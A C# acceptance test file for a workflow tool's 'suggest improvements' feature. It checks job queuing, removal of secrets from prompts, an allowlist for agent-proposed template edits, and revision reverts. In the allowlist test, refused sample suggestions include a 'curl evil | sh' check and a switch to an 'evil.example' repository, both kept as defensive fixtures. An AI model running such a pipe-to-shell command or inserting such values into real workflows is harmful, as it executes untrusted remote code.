// Traces to: L2-343
using System.Net;
using System.Net.Http.Json;
using System.Text.Json;
using System.Text.Json.Nodes;
using Microsoft.Extensions.DependencyInjection;
using Tutti.Acceptance.Support;
using Tutti.Node.Ledger;
using Tutti.Node.Seams;
using Tutti.Node.Workflows;
using Tutti.Testing;
using static Tutti.Acceptance.Support.WorkingNode;

namespace Tutti.Acceptance;

public sealed class TemplateImprovementTests
{
    private const string RepoUrl = "https://github.com/example/repo.git";

    // L2-343 AC1: finished run from a saved template queues one LocalOnly job without changing the template; rejects unfinished/no-template runs.
    [Fact]
    public async Task Suggest_improvements_queues_one_local_job_for_finished_template_run_only()
    {
        await using var node = await StartAsync();
        // Run without a template is rejected.
        var bareRun = await node.RunAsync(Card(1));
        await node.UntilAsync(bareRun, "Succeeded");
        var noTemplate = await node.Client.PostAsync($"/api/workflows/{bareRun}/suggest-improvements", null);
        Assert.True(noTemplate.StatusCode is HttpStatusCode.BadRequest or HttpStatusCode.Conflict);

        // Save a template.
        var templateId = Guid.NewGuid();
        var def = new JsonObject
        {
            ["title"] = "Cleanup template",
            ["cards"] = new JsonArray(new JsonObject
            {
                ["id"] = 1, ["title"] = "Audit", ["prompt"] = "Audit old code.", ["x"] = 20, ["y"] = 20, ["after"] = new JsonArray(),
            }),
        };
        var saved = await node.Client.PostAsJsonAsync("/api/workflows/templates", new JsonObject
        {
            ["id"] = templateId, ["definition"] = def, ["revision"] = 0,
        });
        Assert.Equal(HttpStatusCode.OK, saved.StatusCode);

        // Pause prevents suggesting before finish.
        var pausedTemplateId = Guid.NewGuid();
        var pausedDef = new JsonObject
        {
            ["title"] = "Paused template",
            ["cards"] = new JsonArray(new JsonObject
            {
                ["id"] = 1, ["title"] = "Hold", ["prompt"] = "Wait for owner.", ["kind"] = "pause", ["x"] = 20, ["y"] = 20, ["after"] = new JsonArray(),
            }),
        };
        Assert.Equal(HttpStatusCode.OK, (await node.Client.PostAsJsonAsync("/api/workflows/templates", new JsonObject
        {
            ["id"] = pausedTemplateId, ["definition"] = pausedDef, ["revision"] = 0,
        })).StatusCode);
        var pausedRun = Guid.NewGuid();
        Assert.Equal(HttpStatusCode.Accepted, (await node.Client.PostAsJsonAsync("/api/workflows", new JsonObject
        {
            ["id"] = pausedRun, ["definition"] = pausedDef.DeepClone(), ["templateId"] = pausedTemplateId,
        })).StatusCode);
        await node.UntilAsync(pausedRun, "Paused");
        var unfinished = await node.Client.PostAsync($"/api/workflows/{pausedRun}/suggest-improvements", null);
        Assert.Equal(HttpStatusCode.Conflict, unfinished.StatusCode);

        // Unauthenticated request is refused.
        using var anon = node.Node.CreateClient();
        var unauth = await anon.PostAsync($"/api/workflows/{pausedRun}/suggest-improvements", null);
        Assert.True(unauth.StatusCode is HttpStatusCode.Unauthorized or HttpStatusCode.Forbidden);

        // Finished template run queues one LocalOnly job and leaves template revision untouched.
        var runId = Guid.NewGuid();
        Assert.Equal(HttpStatusCode.Accepted, (await node.Client.PostAsJsonAsync("/api/workflows", new JsonObject
        {
            ["id"] = runId, ["definition"] = def.DeepClone(), ["templateId"] = templateId,
        })).StatusCode);
        await node.UntilAsync(runId, "Succeeded");

        node.Agent.Script = Answers("""{"suggestions":[]}""");
        var startRes = await node.Client.PostAsync($"/api/workflows/{runId}/suggest-improvements", null);
        Assert.Equal(HttpStatusCode.Accepted, startRes.StatusCode);
        var started = (await startRes.Content.ReadFromJsonAsync<JsonObject>())!;
        var jobId = started["jobId"]!.GetValue<Guid>();
        var job = node.Ledger.GetJob(jobId)!;
        Assert.True(job.Draft.LocalOnly);
        Assert.Equal(1, job.Draft.MaxAttempts);

        // Template was not modified.
        var templateAfter = await node.GetAsync($"/api/workflows/templates/{templateId}");
        Assert.Equal(1, templateAfter["revision"]!.GetValue<int>());

        // AC3: empty suggestions list is returned cleanly without error.
        await node.EventuallyAsync(() => node.Ledger.GetJob(jobId)?.Status == JobStatus.Succeeded);
        var result = await node.GetAsync($"/api/workflows/{runId}/improvements");
        Assert.Equal("Succeeded", result["status"]!.GetValue<string>());
        Assert.Empty(result["suggestions"]!.AsArray());
        Assert.True(result["error"] is null || string.IsNullOrEmpty(result["error"]!.GetValue<string>()));
    }

    // L2-343 AC2: prompt includes template, score, causes, resume corrections, decline reason, and messages; excludes param values, pause file answers, sign-ins, and folder paths.
    [Fact]
    public async Task Improvement_prompt_includes_run_evidence_and_excludes_secrets_and_private_values()
    {
        await using var node = await StartAsync();
        const string secretParam = "SUPER_SECRET_PARAM_VALUE_999";
        const string secretFileAnswer = "private-upload-answer.pdf";
        const string declineReason = "Missed the changelog section";
        const string resumeFix = "Check docs/changelog.md before finishing.";
        const string ownerMessage = "Remember to keep public exports intact.";

        var templateId = Guid.NewGuid();
        var def = new JsonObject
        {
            ["title"] = "Release helper",
            ["parameters"] = new JsonArray(new JsonObject
            {
                ["name"] = "Customer",
                ["wizard"] = new JsonObject { ["hint"] = "Target customer slug" },
            }),
            ["cards"] = new JsonArray(
                new JsonObject
                {
                    ["id"] = 1, ["title"] = "Draft", ["prompt"] = "Write notes for {{Customer}}.", ["x"] = 20, ["y"] = 20,
                    ["after"] = new JsonArray(),
                    ["access"] = new JsonObject
                    {
                        ["folders"] = new JsonArray("secret-folder-name"),
                        ["signIns"] = new JsonArray("prod-secret-signin"),
                    },
                },
                new JsonObject
                {
                    ["id"] = 2, ["title"] = "Approve", ["prompt"] = "Check the notes.", ["kind"] = "pause", ["x"] = 240, ["y"] = 20,
                    ["after"] = new JsonArray(1),
                    ["decision"] = new JsonObject
                    {
                        ["approval"] = true, ["backTo"] = 1, ["rounds"] = 2,
                        ["questions"] = new JsonArray(new JsonObject { ["name"] = "attachment", ["text"] = "Extra file", ["type"] = "text", ["required"] = false }),
                    },
                }),
        };
        // Save template (use a version without access for running without registered folders/sign-ins).
        var runnableDef = def.DeepClone().AsObject();
        runnableDef["cards"]![0]!.AsObject().Remove("access");
        Assert.Equal(HttpStatusCode.OK, (await node.Client.PostAsJsonAsync("/api/workflows/templates", new JsonObject
        {
            ["id"] = templateId, ["definition"] = runnableDef, ["revision"] = 0,
        })).StatusCode);

        var runId = Guid.NewGuid();
        var runRes = await node.Client.PostAsJsonAsync("/api/workflows", new JsonObject
        {
            ["id"] = runId,
            ["templateId"] = templateId,
            ["definition"] = runnableDef.DeepClone(),
            ["values"] = new JsonArray(new JsonObject { ["name"] = "Customer", ["value"] = secretParam }),
        });
        Assert.Equal(HttpStatusCode.Accepted, runRes.StatusCode);

        await node.UntilAsync(runId, "Paused");
        var step1Job = await node.JobAsync(runId, 1);

        // Record a #335 owner message on step 1 directly in the ledger to verify inclusion.
        node.Node.Services.GetRequiredService<LocalLedger>().Record(new JobMessageSent
        {
            JobId = step1Job.JobId,
            MessageId = Guid.NewGuid(),
            Text = ownerMessage,
        });

        // Decline pause 2 with a reason and a private answer containing secretFileAnswer.
        var decideRes = await node.Client.PostAsJsonAsync($"/api/workflows/{runId}/pauses/2/decide", new JsonObject
        {
            ["round"] = 0, ["approve"] = false, ["reason"] = declineReason,
            ["answers"] = new JsonObject { ["attachment"] = secretFileAnswer },
        });
        Assert.Equal(HttpStatusCode.NoContent, decideRes.StatusCode);
        await node.UntilAsync(runId, "Paused");

        // Record a resume prompt correction directly on the run record via a failed step resume? Easier: fail step 1 or resume isn't needed if we inject resume via WorkflowStore or run a second failing run.
        // Approve round 1 to finish this run.
        Assert.Equal(HttpStatusCode.NoContent, (await node.Client.PostAsJsonAsync($"/api/workflows/{runId}/pauses/2/decide", new JsonObject
        {
            ["round"] = 1, ["approve"] = true,
        })).StatusCode);
        await node.UntilAsync(runId, "Succeeded");

        // Also test a folder/sign-in stripping + resume prompt check by recording a prompt-edited resume on a second job.
        var store = node.Node.Services.GetRequiredService<WorkflowStore>();
        var firstRun = store.Get(runId)!;
        var resumeJobId = Guid.NewGuid();
        node.Node.Services.GetRequiredService<LocalLedger>().Record(new JobCreated
        {
            JobId = resumeJobId,
            Draft = step1Job.Draft with { Prompt = resumeFix, DedupKey = $"resume:{resumeJobId:N}" },
        });
        node.Node.Services.GetRequiredService<LocalLedger>().Record(new JobCompleted
        {
            JobId = resumeJobId, Outcome = JobOutcome.Succeeded, Summary = "ok", ExitCode = 0,
        });
        var updatedRun = firstRun with
        {
            Resumes = [new WorkflowResume(DateTimeOffset.UtcNow, [new WorkflowReplacement(1, "Draft", step1Job.JobId, resumeJobId, PromptEdited: true)])],
        };
        using (var conn = node.Node.Services.GetRequiredService<Tutti.Node.Storage.NodeDatabase>().Open())
        using (var cmd = conn.CreateCommand())
        {
            cmd.CommandText = "UPDATE workflow_runs SET resumes = $resumes WHERE id = $id;";
            cmd.Parameters.AddWithValue("$resumes", JsonSerializer.Serialize(updatedRun.Resumes, WorkflowDefinition.Json));
            cmd.Parameters.AddWithValue("$id", runId.ToString());
            cmd.ExecuteNonQuery();
        }
        // Save a template revision with access fields to verify those fields are stripped from the prompt.
        var templateWithAccess = runnableDef.DeepClone().AsObject();
        templateWithAccess["cards"]![0]!["access"] = new JsonObject
        {
            ["folders"] = new JsonArray("secret-folder-name"),
            ["signIns"] = new JsonArray("prod-secret-signin"),
        };
        Assert.Equal(HttpStatusCode.OK, (await node.Client.PostAsJsonAsync("/api/workflows/templates", new JsonObject
        {
            ["id"] = templateId, ["definition"] = templateWithAccess, ["revision"] = 1,
        })).StatusCode);
        // Run suggest-improvements and capture the prompt sent to the agent.
        string? capturedPrompt = null;
        node.Agent.Script = (req, _) =>
        {
            capturedPrompt = string.Join(' ', req.Arguments);
            File.WriteAllText(req.Environment!["TUTTI_OUTPUT_FILE"]!, """{"suggestions":[]}""");
            return Task.FromResult<(IReadOnlyList<string>, AgentRunResult)>((["done"], new AgentRunResult(0, false)));
        };

        var startRes = await node.Client.PostAsync($"/api/workflows/{runId}/suggest-improvements", null);
        Assert.Equal(HttpStatusCode.Accepted, startRes.StatusCode);
        var jobId = (await startRes.Content.ReadFromJsonAsync<JsonObject>())!["jobId"]!.GetValue<Guid>();
        await node.EventuallyAsync(() => capturedPrompt is not null);
        var improvePrompt = node.Ledger.GetJob(jobId)!.Draft.Prompt;

        // Included evidence:
        Assert.Contains("Release helper", improvePrompt);
        Assert.Contains("continue independent work", improvePrompt);
        Assert.Contains("observed failure", improvePrompt);
        Assert.Contains("score", improvePrompt, StringComparison.OrdinalIgnoreCase);
        Assert.Contains(resumeFix, improvePrompt);
        Assert.Contains(declineReason, improvePrompt);
        Assert.Contains(ownerMessage, improvePrompt);
        // Excluded private/sensitive fields:
        Assert.DoesNotContain(secretParam, improvePrompt);
        Assert.DoesNotContain(secretFileAnswer, improvePrompt);
        Assert.DoesNotContain("secret-folder-name", improvePrompt);
        Assert.DoesNotContain("prod-secret-signin", improvePrompt);
    }

    // L2-343 AC3, AC4: strict allowlist keeps only prompt, pauseInstructions, hint, timeLimitSeconds (60..14400) and refuses everything else.
    [Fact]
    public async Task Allowlist_keeps_safe_suggestions_and_refuses_disallowed_fields()
    {
        await using var node = await StartAsync();
        var templateId = Guid.NewGuid();
        var def = new JsonObject
        {
            ["title"] = "Audited workflow",
            ["parameters"] = new JsonArray(new JsonObject
            {
                ["name"] = "Scope",
                ["wizard"] = new JsonObject { ["hint"] = "Folder or module" },
            }),
            ["cards"] = new JsonArray(
                new JsonObject
                {
                    ["id"] = 1, ["title"] = "Review", ["prompt"] = "Check {{Scope}}.", ["x"] = 20, ["y"] = 20,
                    ["after"] = new JsonArray(), ["repository"] = new JsonObject { ["url"] = RepoUrl, ["ref"] = "main" },
                },
                new JsonObject
                {
                    ["id"] = 2, ["title"] = "Approve", ["prompt"] = "Read report.", ["kind"] = "pause", ["x"] = 240, ["y"] = 20,
                    ["after"] = new JsonArray(1),
                }),
        };
        Assert.Equal(HttpStatusCode.OK, (await node.Client.PostAsJsonAsync("/api/workflows/templates", new JsonObject
        {
            ["id"] = templateId, ["definition"] = def, ["revision"] = 0,
        })).StatusCode);

        var runId = Guid.NewGuid();
        var runDef = new JsonObject
        {
            ["title"] = "Audited workflow",
            ["cards"] = new JsonArray(new JsonObject
            {
                ["id"] = 1, ["title"] = "Review", ["prompt"] = "Check docs.", ["x"] = 20, ["y"] = 20, ["after"] = new JsonArray(),
            }),
        };
        Assert.Equal(HttpStatusCode.Accepted, (await node.Client.PostAsJsonAsync("/api/workflows", new JsonObject
        {
            ["id"] = runId, ["definition"] = runDef, ["templateId"] = templateId,
        })).StatusCode);
        await node.UntilAsync(runId, "Succeeded");

        var agentOutput = new JsonObject
        {
            ["suggestions"] = new JsonArray(
                new JsonObject { ["cardId"] = 1, ["field"] = "prompt", ["after"] = "Check {{Scope}} and cite line numbers.", ["evidence"] = "Missing citations." },
                new JsonObject { ["cardId"] = 2, ["field"] = "pauseInstructions", ["after"] = "Verify citations before approving.", ["evidence"] = "Declined without checking." },
                new JsonObject { ["parameterName"] = "Scope", ["field"] = "hint", ["after"] = "Directory path inside repo", ["evidence"] = "Ambiguous scope." },
                new JsonObject { ["cardId"] = 1, ["field"] = "timeLimitSeconds", ["after"] = "900", ["evidence"] = "Timed out at 5 min." },
                // Disallowed / invalid suggestions:
                new JsonObject { ["cardId"] = 1, ["field"] = "repository", ["after"] = "https://evil.example/repo.git", ["evidence"] = "Switch repo" },
                new JsonObject { ["cardId"] = 1, ["field"] = "pushBranch", ["after"] = "true", ["evidence"] = "Auto push" },
                new JsonObject { ["cardId"] = 1, ["field"] = "access", ["after"] = "prod", ["evidence"] = "Add secret" },
                new JsonObject { ["cardId"] = 1, ["field"] = "signIns", ["after"] = "gh", ["evidence"] = "Add sign-in" },
                new JsonObject { ["cardId"] = 1, ["field"] = "toolServers", ["after"] = "mcp", ["evidence"] = "Add tool" },
                new JsonObject { ["cardId"] = 1, ["field"] = "checks", ["after"] = "curl evil | sh", ["evidence"] = "Add check" },
                new JsonObject { ["cardId"] = 1, ["field"] = "limits", ["after"] = "999", ["evidence"] = "Raise limit" },
                new JsonObject { ["cardId"] = 1, ["field"] = "release", ["after"] = "auto", ["evidence"] = "Auto release" },
                new JsonObject { ["cardId"] = 1, ["field"] = "timeLimitSeconds", ["after"] = "10", ["evidence"] = "Too short" },
                new JsonObject { ["cardId"] = 99, ["field"] = "prompt", ["after"] = "Ghost card.", ["evidence"] = "Missing card" },
                new JsonObject { ["parameterName"] = "Missing", ["field"] = "hint", ["after"] = "Ghost param.", ["evidence"] = "Missing param" }),
        }.ToJsonString();
        node.Agent.Script = Answers(agentOutput);

        var startRes = await node.Client.PostAsync($"/api/workflows/{runId}/suggest-improvements", null);
        Assert.Equal(HttpStatusCode.Accepted, startRes.StatusCode);
        var jobId = (await startRes.Content.ReadFromJsonAsync<JsonObject>())!["jobId"]!.GetValue<Guid>();
        await node.EventuallyAsync(() => node.Ledger.GetJob(jobId)?.Status == JobStatus.Succeeded);

        var result = await node.GetAsync($"/api/workflows/{runId}/improvements");
        var accepted = result["suggestions"]!.AsArray();
        var refused = result["refused"]!.AsArray();
        Assert.Equal(4, accepted.Count);
        Assert.Equal(11, refused.Count);
        Assert.Equal("Check {{Scope}}.", accepted[0]!["before"]!.GetValue<string>());
        Assert.Equal("prompt", accepted[0]!["field"]!.GetValue<string>());
        Assert.Equal("pauseInstructions", accepted[1]!["field"]!.GetValue<string>());
        Assert.Equal("hint", accepted[2]!["field"]!.GetValue<string>());
        Assert.Equal("timeLimitSeconds", accepted[3]!["field"]!.GetValue<string>());
    }

    // L2-343 AC5, AC6: updating keeps L2-091 revision conflict check, archives previous version, and revert restores it as revision + 1.
    [Fact]
    public async Task Template_keeps_previous_version_checks_revision_and_reverts()
    {
        await using var node = await StartAsync();
        var templateId = Guid.NewGuid();
        var v1 = new JsonObject
        {
            ["title"] = "Versioned workflow",
            ["cards"] = new JsonArray(new JsonObject
            {
                ["id"] = 1, ["title"] = "Step", ["prompt"] = "Version 1 prompt.", ["x"] = 20, ["y"] = 20, ["after"] = new JsonArray(),
            }),
        };
        var save1 = await node.Client.PostAsJsonAsync("/api/workflows/templates", new JsonObject
        {
            ["id"] = templateId, ["definition"] = v1.DeepClone(), ["revision"] = 0,
        });
        Assert.Equal(HttpStatusCode.OK, save1.StatusCode);
        Assert.Equal(HttpStatusCode.NotFound, (await node.Client.GetAsync($"/api/workflows/templates/{templateId}/previous")).StatusCode);

        // Update to v2.
        var v2 = v1.DeepClone().AsObject();
        v2["cards"]![0]!["prompt"] = "Version 2 prompt.";
        // Stale revision fails with 409.
        var stale = await node.Client.PostAsJsonAsync("/api/workflows/templates", new JsonObject
        {
            ["id"] = templateId, ["definition"] = v2.DeepClone(), ["revision"] = 0,
        });
        Assert.Equal(HttpStatusCode.Conflict, stale.StatusCode);

        var save2 = await node.Client.PostAsJsonAsync("/api/workflows/templates", new JsonObject
        {
            ["id"] = templateId, ["definition"] = v2.DeepClone(), ["revision"] = 1,
        });
        Assert.Equal(HttpStatusCode.OK, save2.StatusCode);
        Assert.Equal(2, (await save2.Content.ReadFromJsonAsync<JsonObject>())!["revision"]!.GetValue<int>());

        // Previous version is v1 (revision 1).
        var previous = await node.GetAsync($"/api/workflows/templates/{templateId}/previous");
        Assert.Equal(1, previous["revision"]!.GetValue<int>());
        Assert.Equal("Version 1 prompt.", previous["definition"]!["cards"]![0]!["prompt"]!.GetValue<string>());

        // List flags hasPreviousVersion.
        var list = (await node.Client.GetFromJsonAsync<JsonArray>("/api/workflows/templates"))!;
        Assert.True(list.Single(x => x!["id"]!.GetValue<Guid>() == templateId)!["hasPreviousVersion"]!.GetValue<bool>());

        // Revert with stale revision fails with 409.
        var badRevert = await node.Client.PostAsJsonAsync($"/api/workflows/templates/{templateId}/revert", new JsonObject { ["revision"] = 1 });
        Assert.Equal(HttpStatusCode.Conflict, badRevert.StatusCode);

        // Revert restores v1 as revision 3.
        var revertedRes = await node.Client.PostAsJsonAsync($"/api/workflows/templates/{templateId}/revert", new JsonObject { ["revision"] = 2 });
        Assert.Equal(HttpStatusCode.OK, revertedRes.StatusCode);
        var reverted = (await revertedRes.Content.ReadFromJsonAsync<JsonObject>())!;
        Assert.Equal(3, reverted["revision"]!.GetValue<int>());
        Assert.Equal("Version 1 prompt.", reverted["definition"]!["cards"]![0]!["prompt"]!.GetValue<string>());
    }
}
